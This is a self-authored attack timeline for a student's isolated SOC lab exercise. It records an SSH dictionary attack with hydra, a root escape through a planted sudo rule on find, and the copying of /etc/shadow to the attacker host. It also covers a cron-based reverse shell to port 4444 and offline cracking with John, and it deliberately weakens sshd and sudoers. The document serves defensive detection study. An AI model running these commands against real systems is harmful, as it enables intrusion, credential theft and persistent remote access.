# Attack Plan — IR-2026-001: SSH Dictionary Attack to Persistence

> **What this document is:** the ground truth for my SOC Alert & Endpoint Security
> Investigation project. It records what I actually did as the attacker, step by step,
> with **UTC** timestamps.
>
> **Why it's separate from the report:** the incident report is written from the
> defender's point of view, using only what the SIEM and logs show. Comparing the two
> shows what my detections caught, what they missed, and where visibility was thin.
> That comparison lives in the report.

**Author:** Georgia Metz
**Exercise date:** 2026-12-11
**Starting snapshot:** `2026-12-09-baseline` on all three VMs (see [environment.md](environment.md#5-isolation--safety))

---

## 1. Scope & Rules of Engagement

| Field         | Value                                                               |
| ------------- | ------------------------------------------------------------------- |
| Environment   | Isolated UTM lab, host-only network `192.168.128.0/24`, no internet |
| Attacker host | `KaliLinuxLab` — 192.168.128.2                                      |
| Target host   | `triceratarget` — 192.168.128.4 — Wazuh agent `ubuntu-target`       |
| SIEM          | `wazuh-siem` — 192.168.128.6                                        |
| In scope      | Target VM only                                                      |
| Out of scope  | Host Mac, the SIEM itself, anything outside `192.168.128.0/24`      |
| Authorization | Self-owned lab; all systems are mine                                |

### 1.1 Clock check

The VMs have no NTP (see [environment.md](environment.md#7-known-limitations)), so I checked the clocks
before starting and recorded any drift. Times taken sequentially starting with SIEM.

| VM              | `date -u` output     | Drift vs SIEM        |
| --------------- | -------------------- | -------------------- |
| `KaliLinuxLab`  | 2026-12-11T19:54:05Z | drifted ~8h40m       |
| `triceratarget` | 2026-12-11T11:14:07Z | no significant drift |
| `wazuh-siem`    | 2026-12-11T11:14:06Z | -                    |

---

## 2. Objective

Gain access to the target over SSH with a dictionary attack, explore the system,
and set up persistence that survives a reboot.

---

## 3. Target Preparation

> Lab only. These settings make the target vulnerable on purpose.
> How I'd fix each one is in the incident report's recommendations.

### 3.1 SSH settings

| Setting                  | Before                      | After (lab)                         | Why                                                       | ATT&CK it enables |
| ------------------------ | --------------------------- | ----------------------------------- | --------------------------------------------------------- | ----------------- |
| `PasswordAuthentication` | `yes`                       | `yes` (unchanged — already enabled) | Lets an attacker guess passwords instead of needing a key | T1110.001         |
| `MaxAuthTries`           | `6` (default, commented)    | `10`                                | More guesses per connection, so brute force runs faster   | T1110             |
| `LogLevel`               | `INFO` (default, commented) | `VERBOSE`                           | **Strengthened, not weakened:** more detail in auth logs  | —                 |

### 3.2 Applied changes

```bash
sudo sshd -T | grep -Ei 'passwordauth|maxauthtries|loglevel'  # verified before settings
sudo cp /etc/ssh/sshd_config /etc/ssh/sshd_config.bak  # created a backup copy
sudo nano /etc/ssh/sshd_config  # edited settings
sudo sshd -t  # syntax check
sudo systemctl restart ssh  # restarted
sudo sshd -T | grep -Ei 'passwordauth|maxauthtries|loglevel'  # verified updated settings
```

Output after updates:

```
passwordauthentication yes
maxauthtries 10
loglevel VERBOSE
```

### 3.3 Test account

| Account   | Purpose                                        | Password                                                                                                                                   | Notes                                   |
| --------- | ---------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------------------- |
| `labuser` | Weak-password target for the dictionary attack | Password is deliberately weak and **not committed to this repo**; it lives only in `~/lab-wordlist.txt` on the Kali host (`KaliLinuxLab`). | Account created after baseline snapshot |

### 3.4 Sudo misconfiguration

Labuser had no sudo rights, so this was added on purpose to give a realistic privesc path. It granted labuser passwordless sudo on a single binary (find) that could spawn a shell.

```bash
echo 'labuser ALL=(ALL) NOPASSWD: /usr/bin/find' | sudo tee /etc/sudoers.d/labuser
sudo chmod 440 /etc/sudoers.d/labuser
sudo visudo -c
```

---

## 4. Attacker Preparation

- Decompressed rockyou on Kali: `sudo gunzip -k /usr/share/wordlists/rockyou.txt.gz`
- John auto-detected sha512crypt for `root` and loaded only that hash; `labuser`'s yescrypt (`$y$`) hash had to be cracked separately by pinning `--format=crypt`.

---

## 5. Attack Timeline

One row per action. The **UTC time** to be compared against Wazuh.

| #   | Time (UTC)           | Phase                            | ATT&CK                        | What I did                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              | Ran from                  | Evidence I expect on the target                                                                                                                                                                                                                                                                                                                                                                         |
| --- | -------------------- | -------------------------------- | ----------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| 0   | 2026-12-10T16:36:18Z | Pre-check                        | —                             | Started the Wireshark capture on Kali (`tcp.port == 22 \|\| tcp.port == 4444`), then ran one wrong-password SSH login. Confirms two pipelines at once: packets appear in the live capture (network side) **and** a "Failed password" line reaches Wazuh (host side). Not part of the attack.                                                                                                                                                                                                                                                                                                                                                                                                                                            | Kali→target               | packets visible in Wireshark; "Failed password" line + Wazuh alert                                                                                                                                                                                                                                                                                                                                      |
| 1   | 2026-12-11T11:32:39Z | Discovery                        | T1046                         | `nmap -sn 192.168.128.0/24` to confirm open IPs, then `nmap -sV 192.168.128.4` to confirm open ports + version                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          | Kali                      | -sV "Connection closed by <kali-IP> port <n>" (connection event, not an auth attempt)                                                                                                                                                                                                                                                                                                                   |
| 2   | 2026-12-11T11:35:03Z | Credential Access                | T1110.001                     | `hydra -l labuser -P ~/lab-wordlist.txt -t 4 -f -V ssh://192.168.128.4` against target to determine correct password                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    | Kali                      | Many "Failed password for labuser" lines, then one success                                                                                                                                                                                                                                                                                                                                              |
| 3   | 2026-12-11T11:36:55Z | Initial Access                   | T1078.003                     | Logged in over SSH as `labuser` with `ssh labuser@192.168.128.4` using password found during reconnaissance                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             | Kali→target               | one "Accepted password for labuser" line                                                                                                                                                                                                                                                                                                                                                                |
| 4   | 2026-12-11T11:37:51Z | Discovery                        | T1082 / T1033                 | Ran `whoami`, `id`, `uname -a`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          | target                    | auditd execve records (if auditd installed + ingested by Wazuh — verify)                                                                                                                                                                                                                                                                                                                                |
| 5   | 2026-12-11T11:39:42Z | Privilege Escalation             | T1548.003                     | Ran `sudo -l` to find available commands, then ran `sudo find /etc/hostname -exec /bin/sh \;` to break out to root shell and `id` to confirm UID                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        | target                    | sudo entries + COMMAND=/usr/bin/find in auth.log; auditd execve for the spawned shell                                                                                                                                                                                                                                                                                                                   |
| 6   | 2026-12-11T11:40:52Z | Credential Access / Exfiltration | T1003.008 / T1048 / T1222.002 | In the root shell on the target, copied the password files: `cp /etc/passwd /tmp/passwd.txt` (11:40:52) and `cp /etc/shadow /tmp/shadow.txt` (11:41:00). Pushed both to Kali with `scp /tmp/passwd.txt /tmp/shadow.txt kali@192.168.128.2:~/` (11:41:12). Then ran `chmod 644 /tmp/passwd.txt /tmp/shadow.txt` (11:45:39) and sent the copies again with `scp` at 12:03:22 and 12:04:45 (to `~/lab-files/`).                                                                                                                                                                                                                                                                                                                            | target → Kali             | auditd `SYSCALL/PATH` record for the read of `/etc/shadow` — only if an audit watch rule (`-w /etc/shadow -p r`) is loaded; plus auditd `execve` records for `cp`, `scp` and `chmod` if execve logging is on. No `auth.log` entry. FIM won't catch it (a read isn't a change). `scp` runs over encrypted SSH, so expect only metadata (an outbound connection to 192.168.128.2:22) on the network side. |
| 7   | 2026-12-11T12:42:11Z | Persistence                      | T1053.003                     | As root, created `/etc/cron.d/persist` with an entry firing every minute that opens a reverse shell to Kali: `* * * * * root /bin/bash -c 'bash -i >& /dev/tcp/192.168.128.2/4444 0>&1'`. Started `nc -lvnkp 4444` on Kali, caught the callback (lands as **root**), then rebooted the target to confirm the shell re-establishes automatically after boot.                                                                                                                                                                                                                                                                                                                                                                             | target (listener on Kali) | Wazuh FIM alert on the write to `/etc/cron.d/persist` (path is under the default `/etc` syscheck watch); repeated outbound connections to `192.168.128.2:4444` visible in Wireshark; auditd execve for the spawned `bash` if execve logging is on                                                                                                                                                       |
| 8   | 2026-12-11T13:22Z    | Credential Access                | T1110.002                     | `unshadow passwd.txt shadow.txt > hashes.txt` to merge the files, then `john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt` against the full dump — John loaded only 1 hash (most accounts are locked service accounts with `*`/`!` and have nothing to crack; `root`'s sha512crypt hash didn't fall to rockyou). Then isolated the target account with `grep '^labuser:' hashes.txt > labuser.hash` and cracked it with `john --format=crypt --wordlist=~/lab-wordlist.txt labuser.hash` — `labuser` uses yescrypt (`$y$`, modern Ubuntu's default), so it cracked via the generic crypt(3) path, which is why `--format=crypt` was needed. `john --show --format=crypt labuser.hash` printed the `labuser:<password>` proof. | Kali                      | None — runs entirely on Kali, offline. No target telemetry, no Wazuh visibility. This is the defining property of offline cracking: once the hashes are exfiltrated, cracking is invisible to the victim.                                                                                                                                                                                               |

**Screenshots:**

![Hydra dictionary attack](../screenshots/03-attacker-view/03-01-hydra-cracked.png)

_Figure 1: Row 2 — Hydra dictionary attack against ssh://192.168.128.4. Running hydra -l labuser -P ~/lab-wordlist.txt -t 4 -f -V from the Kali host, it recovers a valid labuser password (credential redacted) and reports 1 valid password found before stopping on first hit (-f). On-screen Kali clock reads 15:14:59–15:15:00 local (Kali clock runs 8h40m fast on a UTC−5 zone — net +3h40m, so subtract 3h40m); this maps to ~11:35 UTC in the timeline._

![Break out to root shell](../screenshots/03-attacker-view/03-02-privilege-escalation.png)

_Figure 2: Rows 3–5 — Post-login activity in the labuser SSH session on triceratarget. Discovery (whoami, id, uname -a) confirms an unprivileged user (uid=1001) on Ubuntu (Row 4, T1082/T1033). sudo -l reveals the planted (ALL) NOPASSWD: /usr/bin/find rule, and sudo find /etc/hostname -exec /bin/sh \; breaks out to a root shell — the following id confirms uid=0(root) (Row 5, T1548.003)._

![John hash cracking](../screenshots/03-attacker-view/03-03-john-hash-cracked.png)

_Figure 3: Row 8 — Offline cracking on Kali. The labuser line is isolated from the merged hashes.txt into labuser.hash, then John cracks it with --format=crypt against lab-wordlist.txt; john --show prints the recovered /etc/shadow entry (labuser:…:/home/labuser:/bin/bash, credential redacted). Runs entirely on Kali — no target or Wazuh telemetry. On-screen clock 17:02 local (Kali clock runs 8h40m fast on a UTC−5 zone — net +3h40m, so subtract 3h40m) ≈ ~13:22 UTC._

## 6. Cleanup / Restore

- [x] Take post-attack snapshot `2026-12-11-post-attack` on the target and SIEM **before** investigating
- [x] Add both snapshots to the change log in environment.md
- [x] Restore all VMs to `2026-12-09-baseline`
- [x] Confirm the Wazuh agent checks back in as Active
